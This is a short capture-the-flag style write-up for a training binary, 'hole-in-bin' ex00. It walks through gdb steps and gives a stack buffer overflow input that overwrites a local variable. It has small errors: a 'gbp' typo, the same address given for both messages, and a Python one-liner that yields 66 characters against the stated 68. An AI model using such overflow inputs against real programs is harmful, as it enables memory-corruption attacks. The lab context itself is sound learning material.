# EX00

### Objective

This level is completed when you see the “you have changed the 'modified' variable” message.

### Binary functionality

After running the binary `./bin` it doesn't do anything and seems to wait for some input. After pressing enter it prints "Try again?".

### Process and solution

![img](https://i.imgur.com/8VtqxpD.png)

We can see that `test   eax,eax` we test if someting is zero. Next instruction `je` jumps to "Try again?" message (0x8048500). If it's not 0 then it continues and prints "you have changed the 'modified' variable" (0x8048500).

Since we can see that the value that we are checking gets set to zero and not changed (`mov    DWORD PTR [esp+0x5c],0x0`) we need to create a buffer overflow to overwrite the 0 to something else.

Process:

```sh
# Start debugging
gbp bin
disassemble main
# set break points for gets function and one instruction after that
break *0x0804840c
break *0x08048411
# set hooks to see more info at break points
define hook-stop
info registers
x/24wx $esp
x/2i $eip
end
r
# we can now see the registers, stack and next 2 instructions
c
# Enter A characters to see the changes in the stack
# All the 41 characres on the stack are the A's we entered
# Count how many characters we need to reach the variable we need to overwrite. It this case its 68 characters
# Examine value of address we need to modify
x/wx $esp+0x5c
# We can see its still 0
# run program again
r
c
AAAABBBBBBBBBBBBBBBBCCCCCCCCCCCCCCCCDDDDDDDDDDDDDDDDEEEEEEEEEEEEFFFF
si
x/wx $esp+0x5c
# now we can see the variable is not 0 anymore
c
# and now we see the "you have changed the 'modified' variable" message

# without gdb
echo "AAAABBBBBBBBBBBBBBBBCCCCCCCCCCCCCCCCDDDDDDDDDDDDDDDDEEEEEEEEEEEEFFFF" | ./bin
# or simple python oneliner
user@hole-in-bin:/opt/hole-in-bin/ex00$ python -c 'print "A"*(4+16*3+14)' | ./bin

> you have changed the 'modified' variable
``